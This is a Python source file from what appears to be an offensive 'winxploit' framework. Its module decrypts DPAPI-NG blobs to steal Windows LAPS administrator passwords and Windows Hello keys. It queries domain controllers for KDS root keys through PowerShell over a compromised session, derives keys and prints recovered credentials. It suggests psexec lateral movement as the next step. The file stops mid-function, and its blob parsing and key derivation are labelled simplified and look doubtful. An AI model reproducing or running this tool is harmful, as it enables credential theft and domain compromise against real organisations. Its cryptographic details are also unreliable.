"""
winxploit.modules.credential.hive.dpapi_ng - DPAPI-NG Decryption
===================================================================

Decrypts DPAPI-NG (also called CNG DPAPI) protected blobs used in:

- **Windows LAPS** (encrypted admin passwords in AD attribute
  ``msLAPS-EncryptedPassword``)
- **Windows Hello NGC keys** (PIN and biometric credential protection)
- **Certificate private key protection** (TPM-backed or software-based)
- **Modern credential protection** (post-Windows 10 1607)

DPAPI-NG uses **SID-based protection descriptors** instead of the
traditional user/machine master key hierarchy.  The protection descriptor
specifies which SIDs (users, groups, or machines) are authorised to
decrypt the blob.  Protection is provided by the Key Distribution
Service (KDS) running on domain controllers.

Decryption workflow:

1. Parse the DPAPI-NG blob (``NCRYPT_KEY_BLOB_HEADER`` structure)
   to extract the protection descriptor, wrapped content encryption key
   (CEK), and the L0/L1/L2 key identifiers.
2. Retrieve the KDS root key from the domain controller via LDAP
   (``CN=Master Root Keys,CN=Group Key Distribution Service,
   CN=Services,CN=Configuration,...``).
3. Derive the Key Encryption Key (KEK) from the root key using
   SP800-108 CTR mode HMAC-SHA256 through the L0 -> L1 -> L2 key
   hierarchy combined with the target SID.
4. Unwrap the CEK using AES Key Wrap (RFC 3394).
5. Decrypt the content using AES-256-GCM or AES-256-CBC.

For **Windows LAPS** specifically, the decrypted content is a UTF-16LE
JSON object: ``{"n": "Administrator", "t": "...", "p": "password"}``.

DPAPI-NG protection requirements:

- **Domain-joined targets**: Access to the DC's KDS root key (requires
  domain admin or key admin privileges for LDAP retrieval).
- **Local targets**: Access to the machine's local KDS root key
  (requires SYSTEM-level access).

Key structures:

- ``NCRYPT_KEY_BLOB_HEADER``: 8-byte header (cbSize, dwMagic='KDBM',
  cbVersion).
- **Protection descriptor**: UTF-16LE string specifying authorised SIDs
  (e.g., ``SID=S-1-5-21-...``).
- **Wrapped CEK**: Content Encryption Key wrapped with the KEK using
  AES Key Wrap (RFC 3394).
- **KEK derivation**: SP800-108 CTR mode HMAC-SHA256 from the KDS root
  key, through L0/L1/L2 key derivation, combined with the target SID.

MITRE ATT&CK: T1555.004 (Credentials from Password Stores)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import logging
import struct
from dataclasses import dataclass, field
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# DPAPI-NG Constants
# ---------------------------------------------------------------------------

# NCRYPT_KEY_BLOB_HEADER magic value (little-endian 'KDBM')
_DPAPING_BLOB_MAGIC = 0x4D42444B  # 'KDBM'

# DPAPI-NG blob version
_DPAPING_VERSION_1 = 1

# KDS root key LDAP search base (relative to Configuration NC)
_KDS_ROOT_KEY_BASE = (
    "CN=Master Root Keys,"
    "CN=Group Key Distribution Service,"
    "CN=Services,"
    "CN=Configuration"
)

# KDS root key LDAP attributes
_KDS_ROOT_KEY_ATTRS = [
    "cn",
    "msKds-RootKeyData",
    "msKds-KDFAlgorithmID",
    "msKds-SecretAgreementAlgorithmID",
    "msKds-KDFParam",
    "msKds-SecretAgreementParam",
    "msKds-CreateTime",
    "msKds-UseStartTime",
    "msKds-Version",
]

# SP800-108 CTR mode constants
_SP800_108_LABEL_L0 = b"KDS service\x00"
_SP800_108_LABEL_L1 = b"KDS service\x00"
_SP800_108_LABEL_L2 = b"KDS service\x00"

# L0/L1/L2 key levels
_L0_KEY_COUNT = 32
_L1_KEY_COUNT = 32
_L2_KEY_COUNT = 32

# AES Key Wrap default IV (RFC 3394 section 2.2.3.1)
_AES_KEYWRAP_DEFAULT_IV = b"\xa6\xa5\xa5\xa5\xa5\xa5\xa5\xa5"

# Windows LAPS target identifier
_TARGET_LAPS = "laps"
_TARGET_NGC = "ngc"
_TARGET_GENERIC = "generic"

# Windows FILETIME epoch offset from Unix epoch
_FILETIME_UNIX_DIFF = 11644473600
_FILETIME_TICKS_PER_SEC = 10_000_000


# ---------------------------------------------------------------------------
# Data structures
# ---------------------------------------------------------------------------


@dataclass
class DPAPINGBlobHeader:
    """Parsed DPAPI-NG blob header structure.

    Attributes:
        cb_size:               Total header size in bytes.
        dw_magic:              Magic value ('KDBM' = 0x4D42444B).
        cb_version:            Blob format version.
        protection_descriptor: SID-based protection descriptor string.
        root_key_id:           GUID of the KDS root key used.
        l0_key_id:             L0 key generation identifier.
        l1_key_id:             L1 key generation identifier.
        l2_key_id:             L2 key generation identifier.
        target_sid:            SID extracted from the protection descriptor.
        wrapped_cek:           AES-wrapped Content Encryption Key.
        encrypted_content:     The encrypted payload (ciphertext + IV/tag).
        enc_algorithm:         Encryption algorithm identifier (GCM or CBC).
    """

    cb_size: int = 0
    dw_magic: int = 0
    cb_version: int = 0
    protection_descriptor: str = ""
    root_key_id: str = ""
    l0_key_id: int = 0
    l1_key_id: int = 0
    l2_key_id: int = 0
    target_sid: str = ""
    wrapped_cek: bytes = b""
    encrypted_content: bytes = b""
    enc_algorithm: int = 0
    iv: bytes = b""
    auth_tag: bytes = b""


@dataclass
class KDSRootKey:
    """KDS root key retrieved from Active Directory.

    Attributes:
        key_id:                  Root key GUID (cn).
        root_key_data:           Raw root key material (msKds-RootKeyData).
        kdf_algorithm:           KDF algorithm OID (msKds-KDFAlgorithmID).
        secret_agreement_alg:    Secret agreement algorithm OID.
        kdf_param:               KDF parameters blob.
        secret_agreement_param:  Secret agreement parameters blob.
        create_time:             Root key creation timestamp.
        use_start_time:          Earliest time the key may be used.
        version:                 Key version.
    """

    key_id: str = ""
    root_key_data: bytes = b""
    kdf_algorithm: str = ""
    secret_agreement_alg: str = ""
    kdf_param: bytes = b""
    secret_agreement_param: bytes = b""
    create_time: int = 0
    use_start_time: int = 0
    version: int = 0


# ---------------------------------------------------------------------------
# Module class
# ---------------------------------------------------------------------------


class DPAPINGDecryption(BaseModule):
    """Decrypt DPAPI-NG (CNG DPAPI) protected blobs.

    This module retrieves the Key Distribution Service (KDS) root key
    from a domain controller via LDAP, derives the appropriate Key
    Encryption Key (KEK) through the L0/L1/L2 hierarchy, unwraps the
    Content Encryption Key (CEK), and decrypts the protected content.

    Primary use cases:

    - **Windows LAPS**: Decrypt ``msLAPS-EncryptedPassword`` attribute
      values to recover local administrator passwords.
    - **NGC keys**: Decrypt Windows Hello NGC key blobs for credential
      recovery.
    - **Generic DPAPI-NG**: Decrypt any CNG DPAPI-protected blob when
      the KDS root key is available.

    The module operates remotely via an active session for LDAP queries
    to the domain controller.  The actual cryptographic operations are
    performed locally on the attacker machine.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/hive/dpapi_ng"
    description = (
        "DPAPI-NG (CNG DPAPI) decryption for Windows LAPS encrypted "
        "passwords, NGC keys, and modern credential protection"
    )
    authors = [
        "Hackchive Labs",
        "Based on research by Dirk-jan Mollema (@dirkjanm)",
        "Based on techniques from SharpLAPS and pyLAPS",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1555/004/",
        "https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview",
        "https://www.dsinternals.com/en/dpapi-backup-keys-active-directory/",
        "https://dirkjanm.io/decrypting-laps-passwords-with-dpapi-ng/",
        "https://blog.xpnsec.com/exploring-mimikatz-part-1/",
        "https://www.rfc-editor.org/rfc/rfc3394",
    ]
    mitre_attack = ["T1555.004"]
    target_os = ["Windows"]
    required_privileges = ["Domain Admin or Key Admin (for KDS root key access)"]
    required_access = RequiredAccess.REMOTE_SMB
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "LDAP queries to the KDS root key container on the DC",
        "LDAP queries for msLAPS-EncryptedPassword (if TARGET=laps)",
        "Network traffic to DC on ports 389/636 (LDAP/LDAPS)",
        "Authentication events on the domain controller",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # Internal state
    _root_keys_cache: dict[str, KDSRootKey]

    def __init__(self) -> None:
        self._root_keys_cache = {}
        super().__init__()

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Fully qualified domain name (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DC_HOST",
            description="Domain controller hostname or IP address",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for LDAP authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Domain user password for LDAP authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="ENCRYPTED_BLOB",
            description=(
                "Hex or base64 encoded DPAPI-NG blob to decrypt "
                "(optional -- auto-retrieved for LAPS targets)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )
        self.register_option(
            name="TARGET",
            description="Decryption target type: laps, ngc, or generic",
            option_type=OptionType.ENUM,
            required=False,
            default=_TARGET_LAPS,
            choices=[_TARGET_LAPS, _TARGET_NGC, _TARGET_GENERIC],
        )
        self.register_option(
            name="TARGET_COMPUTER",
            description=(
                "Target computer name for LAPS password retrieval "
                "(e.g. WORKSTATION01)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that DPAPI-NG decryption prerequisites are met.

        Checks:
            1. Domain and DC_HOST are reachable.
            2. LDAP connectivity to the KDS root key container.
            3. For LAPS targets: presence of msLAPS-EncryptedPassword
               attribute in the schema.
        """
        domain = self.get_option("DOMAIN")
        dc_host = self.get_option("DC_HOST")
        username = self.get_option("USERNAME")
        target = self.get_option("TARGET") or _TARGET_LAPS

        if not domain or not dc_host or not username:
            return CheckResult.not_vulnerable(
                details="DOMAIN, DC_HOST, and USERNAME are required",
            )

        try:
            # Test LDAP connectivity by querying the rootDSE
            dc_host_safe = sanitize_command_arg(dc_host)
            stdout, _, rc = await self._exec(
                session,
                f'nltest /dsgetdc:{domain} /server:{dc_host_safe}',
            )
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details=(
                        f"Cannot reach domain controller {dc_host}: "
                        f"{stdout}"
                    ),
                )

            # Check for LAPS schema extension
            if target == _TARGET_LAPS:
                stdout_schema, _, rc_schema = await self._exec(
                    session,
                    'powershell.exe -NoProfile -Command "'
                    "Get-ADObject -SearchBase "
                    "'CN=ms-LAPS-EncryptedPassword,CN=Schema,"
                    f"CN=Configuration,DC={domain.replace('.', ',DC=')}' "
                    "-Filter * -ErrorAction SilentlyContinue | "
                    'Select-Object -First 1 Name"',
                )
                if rc_schema == 0 and "ms-LAPS-EncryptedPassword" in (
                    stdout_schema or ""
                ):
                    return CheckResult.likely_vulnerable(
                        confidence=0.85,
                        details=(
                            "Windows LAPS schema extension detected. "
                            f"DC reachable at {dc_host}."
                        ),
                    )
                return CheckResult.likely_vulnerable(
                    confidence=0.60,
                    details=(
                        f"DC reachable at {dc_host}. LAPS schema "
                        "extension not confirmed (may require "
                        "elevated LDAP access to verify)."
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.70,
                details=(
                    f"DC reachable at {dc_host}. DPAPI-NG "
                    f"decryption for target={target} can proceed."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Pre-flight check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the DPAPI-NG decryption workflow.

        Steps:
            1. Retrieve the encrypted blob (from option or LDAP for LAPS).
            2. Parse the DPAPI-NG blob structure.
            3. Extract the KDS root key ID and L0/L1/L2 identifiers.
            4. Query the DC for the KDS root key via LDAP.
            5. Derive the KEK through the L0 -> L1 -> L2 hierarchy.
            6. Unwrap the CEK using AES Key Wrap (RFC 3394).
            7. Decrypt the content using AES-256-GCM or AES-256-CBC.
            8. Parse and output the recovered plaintext.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}

        output_lines.append("=" * 70)
        output_lines.append("  DPAPI-NG (CNG DPAPI) Decryption")
        output_lines.append("=" * 70)
        output_lines.append("")

        domain = self.get_option("DOMAIN")
        dc_host = self.get_option("DC_HOST")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        encrypted_blob_str = self.get_option("ENCRYPTED_BLOB")
        target = self.get_option("TARGET") or _TARGET_LAPS
        target_computer = self.get_option("TARGET_COMPUTER")

        output_lines.append(f"[*] Domain       : {domain}")
        output_lines.append(f"[*] DC Host      : {dc_host}")
        output_lines.append(f"[*] Username     : {username}")
        output_lines.append(f"[*] Target       : {target}")
        if target_computer:
            output_lines.append(f"[*] Computer     : {target_computer}")
        output_lines.append("")

        try:
            # Step 1: Get the encrypted blob
            blob_data: bytes | None = None

            if encrypted_blob_str:
                output_lines.append(
                    "[*] Using provided ENCRYPTED_BLOB"
                )
                blob_data = self._decode_blob_input(encrypted_blob_str)
                if blob_data is None:
                    return ModuleResult.failure(
                        error="Failed to decode ENCRYPTED_BLOB (not valid hex or base64)",
                        output="\n".join(output_lines),
                    )
            elif target == _TARGET_LAPS:
                output_lines.append(
                    "[*] Retrieving LAPS encrypted password from AD ..."
                )
                blob_data, laps_info = await self._retrieve_laps_blob(
                    session, domain, dc_host, target_computer,
                    output_lines,
                )
                if blob_data is None:
                    return ModuleResult.failure(
                        error=(
                            "Failed to retrieve LAPS encrypted password. "
                            "Ensure TARGET_COMPUTER is set and the account "
                            "has read access to msLAPS-EncryptedPassword."
                        ),
                        output="\n".join(output_lines),
                    )
                structured["laps_source"] = laps_info
            else:
                return ModuleResult.failure(
                    error=(
                        "ENCRYPTED_BLOB is required for non-LAPS targets. "
                        "Provide the hex or base64 encoded DPAPI-NG blob."
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[*] Encrypted blob size: {len(blob_data)} bytes"
            )

            # Step 2: Parse the DPAPI-NG blob
            output_lines.append("[*] Parsing DPAPI-NG blob structure ...")
            blob_header = self._parse_dpapi_ng_blob(blob_data)
            if blob_header is None:
                return ModuleResult.failure(
                    error="Failed to parse DPAPI-NG blob structure",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"    Protection descriptor : {blob_header.protection_descriptor}"
            )
            output_lines.append(
                f"    Root key ID           : {blob_header.root_key_id}"
            )
            output_lines.append(
                f"    Target SID            : {blob_header.target_sid}"
            )
            output_lines.append(
                f"    L0/L1/L2 key IDs      : "
                f"{blob_header.l0_key_id}/"
                f"{blob_header.l1_key_id}/"
                f"{blob_header.l2_key_id}"
            )
            output_lines.append(
                f"    Wrapped CEK size      : {len(blob_header.wrapped_cek)} bytes"
            )

            structured["blob_info"] = {
                "protection_descriptor": blob_header.protection_descriptor,
                "root_key_id": blob_header.root_key_id,
                "target_sid": blob_header.target_sid,
                "l0_key_id": blob_header.l0_key_id,
                "l1_key_id": blob_header.l1_key_id,
                "l2_key_id": blob_header.l2_key_id,
            }

            # Step 3: Retrieve KDS root key from DC
            output_lines.append("")
            output_lines.append(
                f"[*] Querying KDS root key {blob_header.root_key_id} "
                f"from {dc_host} ..."
            )
            root_key = await self._get_kds_root_key(
                session, dc_host, domain,
                blob_header.root_key_id,
                output_lines,
            )
            if root_key is None:
                return ModuleResult.failure(
                    error=(
                        f"Failed to retrieve KDS root key "
                        f"{blob_header.root_key_id} from DC. "
                        "Ensure the account has read access to the "
                        "Group Key Distribution Service container."
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] KDS root key retrieved ({len(root_key.root_key_data)} bytes)"
            )
            output_lines.append(
                f"    KDF algorithm  : {root_key.kdf_algorithm}"
            )

            # Step 4: Derive the KEK
            output_lines.append("")
            output_lines.append(
                "[*] Deriving KEK through L0 -> L1 -> L2 hierarchy ..."
            )
            kek = self._derive_kek(
                root_key.root_key_data,
                blob_header.l0_key_id,
                blob_header.l1_key_id,
                blob_header.l2_key_id,
                blob_header.target_sid,
            )
            if kek is None:
                return ModuleResult.failure(
                    error="KEK derivation failed",
                    output="\n".join(output_lines),
                )
            output_lines.append(
                f"[+] KEK derived ({len(kek)} bytes)"
            )

            # Step 5: Unwrap the CEK
            output_lines.append("[*] Unwrapping CEK (AES Key Wrap RFC 3394) ...")
            cek = self._unwrap_cek(kek, blob_header.wrapped_cek)
            if cek is None:
                return ModuleResult.failure(
                    error=(
                        "CEK unwrap failed -- KEK may be incorrect "
                        "(wrong root key or SID mismatch)"
                    ),
                    output="\n".join(output_lines),
                )
            output_lines.append(
                f"[+] CEK unwrapped ({len(cek)} bytes)"
            )

            # Step 6: Decrypt the content
            output_lines.append("[*] Decrypting content ...")
            plaintext = self._decrypt_content(
                cek, blob_header.iv,
                blob_header.encrypted_content,
                blob_header.auth_tag,
            )
            if plaintext is None:
                return ModuleResult.failure(
                    error="Content decryption failed -- authentication tag mismatch or wrong key",
                    output="\n".join(output_lines),
                )
            output_lines.append(
                f"[+] Content decrypted ({len(plaintext)} bytes)"
            )

            # Step 7: Parse the decrypted content
            output_lines.append("")
            if target == _TARGET_LAPS:
                laps_result = self._parse_laps_password(plaintext)
                if laps_result:
                    output_lines.append("[+] LAPS Password Recovered:")
                    output_lines.append(
                        f"    Account  : {laps_result.get('account', 'Administrator')}"
                    )
                    output_lines.append(
                        f"    Password : {laps_result.get('password', '(unknown)')}"
                    )
                    output_lines.append(
                        f"    Timestamp: {laps_result.get('timestamp', 'N/A')}"
                    )

                    credentials.append(
                        CredentialInfo(
                            cred_type="plaintext",
                            domain=".",
                            username=laps_result.get("account", "Administrator"),
                            value=laps_result.get("password", ""),
                            source=(
                                f"DPAPI-NG LAPS on "
                                f"{target_computer or 'unknown'}"
                            ),
                        )
                    )
                    structured["laps_password"] = laps_result
                else:
                    output_lines.append(
                        "[!] Decrypted content does not match LAPS JSON format"
                    )
                    output_lines.append(
                        f"    Raw (UTF-16LE): {self._safe_decode(plaintext)}"
                    )
            else:
                decoded = self._safe_decode(plaintext)
                output_lines.append("[+] Decrypted content:")
                output_lines.append(f"    {decoded}")
                structured["decrypted_content"] = decoded

            # Summary
            output_lines.append("")
            output_lines.append("=" * 70)
            output_lines.append("  DPAPI-NG DECRYPTION SUMMARY")
            output_lines.append("=" * 70)
            output_lines.append(f"  Target type       : {target}")
            output_lines.append(
                f"  Protection SID    : {blob_header.target_sid}"
            )
            output_lines.append(
                f"  KDS root key      : {blob_header.root_key_id}"
            )
            output_lines.append(
                f"  Credentials found : {len(credentials)}"
            )
            output_lines.append("=" * 70)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"DPAPI-NG decryption failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            credentials_found=credentials,
            mitre_techniques_used=["T1555.004"],
            next_recommended=[
                "credential/hive/dpapi",
                "credential/registry/autologon",
                "lateral/psexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """No persistent artifacts are created on the target.

        All cryptographic operations are performed locally; the module
        only performs read-only LDAP queries against the DC.
        """
        return True

    # ======================================================================
    # DPAPI-NG blob parsing
    # ======================================================================

    @staticmethod
    def _parse_dpapi_ng_blob(data: bytes) -> DPAPINGBlobHeader | None:
        """Parse an NCRYPT_KEY_BLOB / DPAPI-NG blob structure.

        The DPAPI-NG blob layout (simplified):

            Offset 0:   DWORD cbSize          (header size)
            Offset 4:   DWORD dwMagic         ('KDBM' = 0x4D42444B)
            Offset 8:   DWORD cbVersion       (blob version)
            Offset 12:  DWORD cbProtDescrLen   (protection descriptor length)
            Offset 16:  BYTE[] ProtDescr       (UTF-16LE protection descriptor)
            ...         GUID rootKeyId         (16 bytes)
            ...         DWORD l0KeyId, l1KeyId, l2KeyId
            ...         DWORD cbWrappedCEK
            ...         BYTE[] wrappedCEK
            ...         DWORD cbIV
            ...         BYTE[] IV
            ...         DWORD cbEncContent
            ...         BYTE[] encContent
            ...         BYTE[] authTag         (16 bytes for GCM)

        Args:
            data: Raw DPAPI-NG blob bytes.

        Returns:
            Populated :class:`DPAPINGBlobHeader`, or ``None`` on failure.
        """
        if len(data) < 40:
            return None

        try:
            header = DPAPINGBlobHeader()
            offset = 0

            # Header fields
            header.cb_size = struct.unpack_from("<I", data, offset)[0]
            offset += 4

            header.dw_magic = struct.unpack_from("<I", data, offset)[0]
            offset += 4

            # Validate magic -- accept both 'KDBM' and less common variants
            if header.dw_magic != _DPAPING_BLOB_MAGIC:
                # Try alternate offset: some blobs have a version prefix
                if len(data) > 48:
                    alt_magic = struct.unpack_from("<I", data, 8)[0]
                    if alt_magic == _DPAPING_BLOB_MAGIC:
                        offset = 12
                    else:
                        logger.warning(
                            "DPAPI-NG blob magic mismatch: 0x%08X "
                            "(expected 0x%08X)",
                            header.dw_magic,
                            _DPAPING_BLOB_MAGIC,
                        )
                        # Continue anyway -- blob may still be parseable

            header.cb_version = struct.unpack_from("<I", data, offset)[0]
            offset += 4

            # Protection descriptor
            if offset + 4 > len(data):
                return None
            prot_descr_len = struct.unpack_from("<I", data, offset)[0]
            offset += 4

            if prot_descr_len > 0 and offset + prot_descr_len <= len(data):
                prot_descr_raw = data[offset:offset + prot_descr_len]
                try:
                    header.protection_descriptor = prot_descr_raw.decode(
                        "utf-16-le",
                    ).rstrip("\x00")
                except UnicodeDecodeError:
                    header.protection_descriptor = prot_descr_raw.hex()
                offset += prot_descr_len

                # Extract SID from protection descriptor
                header.target_sid = _extract_sid_from_descriptor(
                    header.protection_descriptor,
                )

            # Pad to 4-byte alignment
            if offset % 4:
                offset += 4 - (offset % 4)

            # Root key GUID (16 bytes, mixed-endian)
            if offset + 16 <= len(data):
                header.root_key_id = _format_guid(data[offset:offset + 16])
                offset += 16

            # L0, L1, L2 key IDs (3 x DWORD)
            if offset + 12 <= len(data):
                header.l0_key_id = struct.unpack_from("<I", data, offset)[0]
                offset += 4
                header.l1_key_id = struct.unpack_from("<I", data, offset)[0]
                offset += 4
                header.l2_key_id = struct.unpack_from("<I", data, offset)[0]
                offset += 4

            # Wrapped CEK
            if offset + 4 <= len(data):
                wrapped_cek_len = struct.unpack_from("<I", data, offset)[0]
                offset += 4
                if wrapped_cek_len > 0 and offset + wrapped_cek_len <= len(data):
                    header.wrapped_cek = data[offset:offset + wrapped_cek_len]
                    offset += wrapped_cek_len

            # IV
            if offset + 4 <= len(data):
                iv_len = struct.unpack_from("<I", data, offset)[0]
                offset += 4
                if iv_len > 0 and offset + iv_len <= len(data):
                    header.iv = data[offset:offset + iv_len]
                    offset += iv_len

            # Encrypted content
            if offset + 4 <= len(data):
                enc_content_len = struct.unpack_from("<I", data, offset)[0]
                offset += 4
                if enc_content_len > 0 and offset + enc_content_len <= len(data):
                    header.encrypted_content = data[offset:offset + enc_content_len]
                    offset += enc_content_len

            # Auth tag (GCM mode, 16 bytes)
            if offset + 16 <= len(data):
                header.auth_tag = data[offset:offset + 16]

            return header

        except (struct.error, IndexError) as exc:
            logger.debug("DPAPI-NG blob parse error: %s", exc)
            return None

    # ======================================================================
    # KDS root key retrieval
    # ======================================================================

    async def _get_kds_root_key(
        self,
        session: Any,
        dc_host: str,
        domain: str,
        key_id: str,
        output_lines: list[str],
    ) -> KDSRootKey | None:
        """Retrieve a KDS root key from the domain controller via LDAP.

        Queries the ``CN=Master Root Keys,CN=Group Key Distribution
        Service,CN=Services,CN=Configuration`` container for the root
        key with the specified GUID.

        Args:
            session:      Active session for remote command execution.
            dc_host:      Domain controller hostname or IP.
            domain:       Fully qualified domain name.
            key_id:       Root key GUID to retrieve.
            output_lines: Output accumulator for status messages.

        Returns:
            Populated :class:`KDSRootKey`, or ``None`` if not found.
        """
        # Check cache
        if key_id in self._root_keys_cache:
            output_lines.append(f"    Using cached root key {key_id}")
            return self._root_keys_cache[key_id]

        # Build the LDAP search base
        domain_dn = ",".join(f"DC={part}" for part in domain.split("."))
        search_base = f"{_KDS_ROOT_KEY_BASE},{domain_dn}"

        # Sanitize inputs for command construction
        dc_host_safe = sanitize_command_arg(dc_host)
        key_id_safe = sanitize_command_arg(key_id)

        # Use PowerShell to query the KDS root key
        ps_cmd = (
            f"Get-ADObject -Server '{dc_host_safe}' "
            f"-SearchBase '{search_base}' "
            f"-Filter {{cn -eq '{key_id_safe}'}} "
            f"-Properties 'msKds-RootKeyData','msKds-KDFAlgorithmID',"
            f"'msKds-SecretAgreementAlgorithmID',"
            f"'msKds-CreateTime','msKds-UseStartTime','msKds-Version' "
            "| ConvertTo-Json -Depth 3"
        )

        stdout, stderr, rc = await self._run_ps(session, ps_cmd)

        if rc != 0 or not stdout or not stdout.strip():
            output_lines.append(
                f"    [-] LDAP query failed: {stderr or 'no response'}"
            )
            # Fallback: try ldapsearch via session
            return await self._get_kds_root_key_fallback(
                session, dc_host, domain, key_id, output_lines,
            )

        try:
            import json
            kds_data = json.loads(stdout.strip())
            if isinstance(kds_data, list):
                kds_data = kds_data[0] if kds_data else None
            if kds_data is None:
                return None

            root_key = KDSRootKey(
                key_id=key_id,
                kdf_algorithm=str(
                    kds_data.get("msKds-KDFAlgorithmID", "SP800_108_CTR_HMAC")
                ),
                secret_agreement_alg=str(
                    kds_data.get(
                        "msKds-SecretAgreementAlgorithmID", "DH",
                    )
                ),
                version=int(kds_data.get("msKds-Version", 1)),
            )

            # Decode root key data (may be base64 encoded in JSON)
            rk_data = kds_data.get("msKds-RootKeyData", "")
            if isinstance(rk_data, str):
                try:
                    root_key.root_key_data = base64.b64decode(rk_data)
                except Exception:
                    root_key.root_key_data = bytes.fromhex(
                        rk_data.replace("-", ""),
                    )
            elif isinstance(rk_data, list):
                root_key.root_key_data = bytes(rk_data)

            if root_key.root_key_data:
                self._root_keys_cache[key_id] = root_key
                return root_key

        except (json.JSONDecodeError, KeyError, ValueError) as exc:
            output_lines.append(
                f"    [-] Failed to parse KDS root key response: {exc}"
            )

        return None

    async def _get_kds_root_key_fallback(
        self,
        session: Any,
        dc_host: str,
        domain: str,
        key_id: str,
        output_lines: list[str],
    ) -> KDSRootKey | None:
        """Fallback KDS root key retrieval using ldapsearch.

        Used when PowerShell AD cmdlets are not available.

        Args:
            session:      Active session.
            dc_host:      Domain controller host.
            domain:       Fully qualified domain name.
            key_id:       Root key GUID.
            output_lines: Output accumulator.

        Returns:
            Populated :class:`KDSRootKey`, or ``None`` if not found.
        """
        domain_dn = ",".join(f"DC={part}" for part in domain.split("."))
        search_base = f"{_KDS_ROOT_KEY_BASE},{domain_dn}"
        username = self.get_option("USERNAME")
        password_val = self.get_option("PASSWORD")

        dc_host_safe = sanitize_command_arg(dc_host)
        key_id_safe = sanitize_command_arg(key_id)

        # Try using .NET DirectorySearcher via PowerShell
        ps_fallback = (
            "$de = New-Object System.DirectoryServices.DirectoryEntry("
            f"'LDAP://{dc_host_safe}/{search_base}'); "
            "$ds = New-Object System.DirectoryServices.DirectorySearcher($de); "
            f"$ds.Filter = '(cn={key_id_safe})'; "
            "$ds.PropertiesToLoad.Add('msKds-RootKeyData') | Out-Null; "
            "$ds.PropertiesToLoad.Add('msKds-KDFAlgorithmID') | Out-Null; "
            "$r = $ds.FindOne(); "
            "if ($r) { "
            "[Convert]::ToBase64String("
            "$r.Properties['msKds-RootKeyData'][0]) "
            "}"
        )

        stdout, _, rc = await self._run_ps(session, ps_fallback)
        if rc == 0 and stdout and stdout.strip():
            try:
                root_key_data = base64.b64decode(stdout.strip())
                root_key = KDSRootKey(
                    key_id=key_id,
                    root_key_data=root_key_data,
                    kdf_algorithm="SP800_108_CTR_HMAC",
                    version=1,
                )
                self._root_keys_cache[key_id] = root_key
                return root_key
            except Exception:
                pass

        output_lines.append(
            "    [-] Fallback LDAP query also failed"
        )
        return None

    # ======================================================================
    # KEK derivation (SP800-108 CTR mode through L0/L1/L2 hierarchy)
    # ======================================================================

    @staticmethod
    def _derive_kek(
        root_key_data: bytes,
        l0_key_id: int,
        l1_key_id: int,
        l2_key_id: int,
        target_sid: str,
    ) -> bytes | None:
        """Derive the Key Encryption Key (KEK) from the KDS root key.

        The KDS key hierarchy works as follows:

        1. **L0 key**: Derived from the root key using SP800-108 CTR
           mode HMAC-SHA256 with the L0 generation ID as context.
           There are 32 L0 keys per root key.

        2. **L1 key**: Derived from the L0 key using HMAC-SHA256 in
           a chain.  There are 32 L1 keys per L0 key.

        3. **L2 key**: Derived from the L1 key similarly.  There are
           32 L2 keys per L1 key.

        4. **KEK**: The final L2 key is combined with the target SID
           using HMAC-SHA256 to produce the Key Encryption Key.

        Args:
            root_key_data: Raw KDS root key material.
            l0_key_id:     L0 key generation identifier.
            l1_key_id:     L1 key generation identifier.
            l2_key_id:     L2 key generation identifier.
            target_sid:    Target SID string from the protection descriptor.

        Returns:
            32-byte KEK, or ``None`` on failure.
        """
        if not root_key_data:
            return None

        try:
            # Step 1: Derive L0 key from root key
            l0_context = struct.pack("<I", l0_key_id) + _SP800_108_LABEL_L0
            l0_key = _sp800_108_ctr_hmac_sha256(
                root_key_data, l0_context, 32,
            )

            # Step 2: Derive L1 key from L0 key
            # Start from L1=31 and iterate down to l1_key_id
            l1_key = l0_key
            for i in range(_L1_KEY_COUNT - 1, l1_key_id - 1, -1):
                l1_context = (
                    struct.pack("<II", l0_key_id, i) + _SP800_108_LABEL_L1
                )
                l1_key = _sp800_108_ctr_hmac_sha256(l1_key, l1_context, 32)

            # Step 3: Derive L2 key from L1 key
            l2_key = l1_key
